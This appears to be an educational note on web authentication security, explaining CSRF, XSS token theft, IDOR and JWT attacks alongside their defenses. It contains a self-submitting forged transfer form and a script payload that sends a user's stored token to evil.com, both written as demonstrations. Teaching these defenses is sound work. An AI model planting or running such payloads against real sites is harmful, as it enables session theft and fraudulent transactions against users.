# Auth security: common attacks and their defenses

### Attack 1: CSRF (Cross-Site Request Forgery)

**The cause:** the browser **sends cookies automatically** to a server, even when the request was started by a different website.

**The setup:** you're logged into `bank.com`. Your browser holds `Cookie: session_id=a8f3k2m9x7q1w4e6`.

**The attack:** you open `evil.com`, and its page contains:
```html
<form action="https://bank.com/transfer" method="POST" id="f">
  <input type="hidden" name="to" value="attacker">
  <input type="hidden" name="amount" value="50000">
</form>
<script>document.getElementById("f").submit();</script>
```

Your browser sends:
```
POST /transfer HTTP/1.1
Host: bank.com
Cookie: session_id=a8f3k2m9x7q1w4e6          ← attached automatically
Content-Type: application/x-www-form-urlencoded
Content-Length: 24

to=attacker&amount=50000
```

bank.com sees a valid session cookie, so the transfer goes through. The attacker never saw your cookie. They made **your browser** use it.

**Prevention:**

| Defense | How it works |
|---|---|
| `SameSite=Lax` or `Strict` on the cookie | The browser doesn't attach the cookie to cross-site POST requests. This is the main defense today. `Lax` still sends it on top-level `GET` navigations, so a `GET` endpoint must never change state. "Same site" is also looser than "same origin": a hostile page on a sibling subdomain is same-site. |
| CSRF token | The server puts a random value in its own forms (`<input name="csrf_token" value="r4nd0m">`) and requires it on POST. evil.com can't read it, so it can't include it. The value is tied to the session, or sent both as a cookie and a request field and compared ("double submit"). |
| Check the `Origin` header | The browser sets `Origin: https://evil.com` on the request, and the server rejects origins that aren't its own. `Sec-Fetch-Site` gives the same signal. |
| Use an `Authorization: Bearer` header | Browsers never attach it automatically, so CSRF doesn't apply. |

**CORS is not a CSRF defense.** CORS controls whether a page may *read* a cross-origin response. The forged form above is a "simple" request that the browser sends anyway. The server has already acted before CORS matters.

### Attack 2: XSS (Cross-Site Scripting) token theft

**The cause:** the attacker gets **their JavaScript to run on your site's page**, usually through user input that the site displays without escaping.

**The setup:** shop.com shows product reviews exactly as they were typed. The attacker posts this review:
```html
Great product! <script>fetch("https://evil.com/steal?t=" + localStorage.getItem("token"))</script>
```

Every user who opens that page runs the script. The browser sends the attacker:
```
GET /steal?t=eyJhbGciOiJIUzI1NiJ9... HTTP/1.1
Host: evil.com
```

The attacker now has the victim's token and uses it:
```
GET /orders HTTP/1.1
Host: shop.com
Authorization: Bearer eyJhbGciOiJIUzI1NiJ9...
```

**Prevention:**

| Defense | How it works |
|---|---|
| Escape output | Display `<script>` as text (`&lt;script&gt;`), never as HTML. Frameworks like React do this by default. |
| `HttpOnly` cookie for tokens | JavaScript can't read it, so the script can't steal it. The injected script can still send requests from the victim's browser, and the cookie goes along automatically, so XSS remains dangerous. It just can't take the credential away with it. |
| Don't store tokens in `localStorage` | Any script on the page can read `localStorage` |
| `Content-Security-Policy` header | `Content-Security-Policy: script-src 'self'` makes the browser refuse inline scripts and scripts from other domains |
| Short token expiry | A stolen token stops working soon |

**The trade-off between attacks 1 and 2:**
- Token in an `HttpOnly` cookie: safe from XSS theft, but needs CSRF protection
- Token in `localStorage` + `Authorization` header: safe from CSRF, but vulnerable to XSS theft
- A common choice: an `HttpOnly; Secure; SameSite=Lax` cookie

### Attack 3: IDOR (Insecure Direct Object Reference)

**The cause:** the server authenticates the user, but **doesn't check that the user owns the resource**.

**The attack:** amit is logged in and views his own order, then changes the number:
```
GET /orders/42 HTTP/1.1          ← his own order
Authorization: Bearer <amit's valid token>

GET /orders/43 HTTP/1.1          ← ravi's order, and the server returns it
Authorization: Bearer <amit's valid token>
```

A script that loops through 1 to 1,000,000 downloads every customer's data.

**Prevention:** an ownership check on every resource access (`WHERE id = %s AND owner_id = current_user`, no row → 404). The full explanation and code are in [08_authorization](../08_authorization/notes.md), under "Model 2: Ownership".

- Random IDs (UUIDs) can't be guessed. This **adds** protection but does not replace the ownership check.
- Test it: call the API with user A's token on user B's resource. The result should be 403 or 404.

IDOR is the most common API vulnerability. It's API1:2023 in the OWASP API Security Top 10, under the name "Broken Object Level Authorization" (BOLA).

### Other attacks to know

| Attack | What happens | Prevention |
|---|---|---|
| **Brute force** | Trying thousands of passwords on one account | Rate limiting, account lockout, CAPTCHA |
| **Credential stuffing** | Using username/password pairs leaked from other sites | MFA, breached-password checks |
| **Token leakage in URLs** | `?token=...` ends up in server logs and browser history | Send tokens in headers, never in URLs |
| **Replay** | Resending a captured valid request | Short expiry; timestamps in signed requests (HMAC) |
| **JWT `alg: none`** | Attacker sets the header to `{"alg":"none"}` and removes the signature. A badly built server accepts it. | The server must enforce the expected algorithm, e.g. `jwt.decode(token, key, algorithms=["RS256"])` |
| **JWT algorithm confusion** | The server is configured for RS256 but lets the token pick `alg`. The attacker sets `HS256` and signs with the server's *public* key (which is public) as the HMAC secret. The server then verifies it with that same key and accepts it. | Pin the algorithm and the key type when verifying. Never read `alg` from the token to choose the method. |
| **Session fixation** | Attacker plants a known session ID in the victim's browser, waits for them to log in, and then uses the same ID | Issue a new session ID on login |
| **Open or loose `redirect_uri`** | In OAuth, an attacker gets the authorization code sent to their own URL | Exact string match against registered redirect URIs |
| **Plaintext password storage** | A database leak exposes every password | Store only bcrypt or argon2 hashes |
| **Missing HTTPS** | Credentials readable on the network | HTTPS everywhere + `Strict-Transport-Security` header |

### Summary

| Attack | Targets | Root cause | Main fix |
|---|---|---|---|
| CSRF | Cookie sessions | Browser sends cookies automatically | `SameSite` cookie, CSRF token |
| XSS theft | Tokens readable by JavaScript | Attacker's script runs on your page | Escape output, `HttpOnly`, CSP |
| IDOR | Any API | Missing ownership check | `WHERE owner_id = current_user` |
